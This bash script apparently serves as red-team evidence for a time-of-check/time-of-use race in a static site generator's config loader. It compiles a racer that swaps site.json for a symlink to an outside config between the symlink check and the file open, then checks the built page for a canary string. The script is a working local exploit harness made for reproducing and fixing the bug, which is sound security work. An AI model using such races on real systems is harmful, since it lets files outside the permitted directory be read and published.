#!/usr/bin/env bash
# Cycle 9 re-attack evidence: SSG-07 TOCTOU race (race-only).
# A concurrent writer exchanges a regular site.json (or --config alt.json)
# with a symlink to an external config between load_config's fs.is_symlink
# check (ssg/src/config.quill:179) and fopen (runtime/quill_rt.c:2886 via
# ssg/src/util.quill:217). When the race is won, the external config is read
# and published. Requires write access to the site directory during build.
# Usage: repro_toctou.sh [default|cfg]
set -u
ROOT="$(cd "$(dirname "$0")/../../../.." && pwd)"
SSG="${SSG_BIN:-$ROOT/ssg/src/.quill/main}"
MODE="${1:-default}"
W="$(mktemp -d "${TMPDIR:-/tmp}/quill-ssgtoctou.XXXXXX")"
trap 'rm -rf "$W"' EXIT
mkdir -p "$W/site" "$W/outside"
mk_site() {
    mkdir -p "$1/content" "$1/templates" "$1/static"
    for nm in index.html page.html; do
        printf '<html>{{ site.title }}|{{{content}}}</html>\n' > "$1/templates/$nm"
    done
    printf '# Home\n\nbody\n' > "$1/content/index.md"
    printf '{"title":"%s","content_dir":"content","templates_dir":"templates","static_dir":"static","output_dir":"dist","incremental":false}\n' "$2" > "$1/site.json"
}
mk_site "$W/site" IN_SITE_TITLE_OK
mk_site "$W/outside" OUTSIDE_CONFIG_SECRET_4242
cc -O2 -pthread "$ROOT/redteam/mission/cycle9/ssg_config_toctou/racer_ex.c" -o "$W/racer" || exit 2

if [ "$MODE" = cfg ]; then
    name="alt.json"; swap="alt_swap"
    cp "$W/site/site.json" "$W/site/$name"
    ln -s "$W/outside/site.json" "$W/site/$swap"
    for i in 1 2 3; do
        (cd "$W/site" && rm -rf dist && timeout 5 "$W/racer" "$SSG" "$W/site" "$name" "$swap" "$W/site/dist/index.html" "$name" >/dev/null 2>&1)
        if grep -q OUTSIDE_CONFIG_SECRET_4242 "$W/site/dist/index.html" 2>/dev/null; then
            echo "LEAK cfg trial $i (TOCTOU window): external config read and published"
            exit 0
        fi
        (cd "$W/site" && [ -L "$name" ] && mv "$name" t && mv "$swap" "$name" && mv t "$swap"; true)
    done
    echo "no cfg leak in 3 trials"
    exit 1
fi

name="site.json"; swap="swap"
ln -s "$W/outside/site.json" "$W/site/$swap"
for i in 1 2 3; do
    (cd "$W/site" && rm -rf dist && timeout 5 "$W/racer" "$SSG" "$W/site" "$name" "$swap" "$W/site/dist/index.html" >/dev/null 2>&1)
    if grep -q OUTSIDE_CONFIG_SECRET_4242 "$W/site/dist/index.html" 2>/dev/null; then
        echo "LEAK default trial $i (TOCTOU window): external config read and published"
        exit 0
    fi
    (cd "$W/site" && [ -L "$name" ] && mv "$name" t && mv "$swap" "$name" && mv t "$swap"; true)
done
echo "no default leak in 3 trials"
exit 1
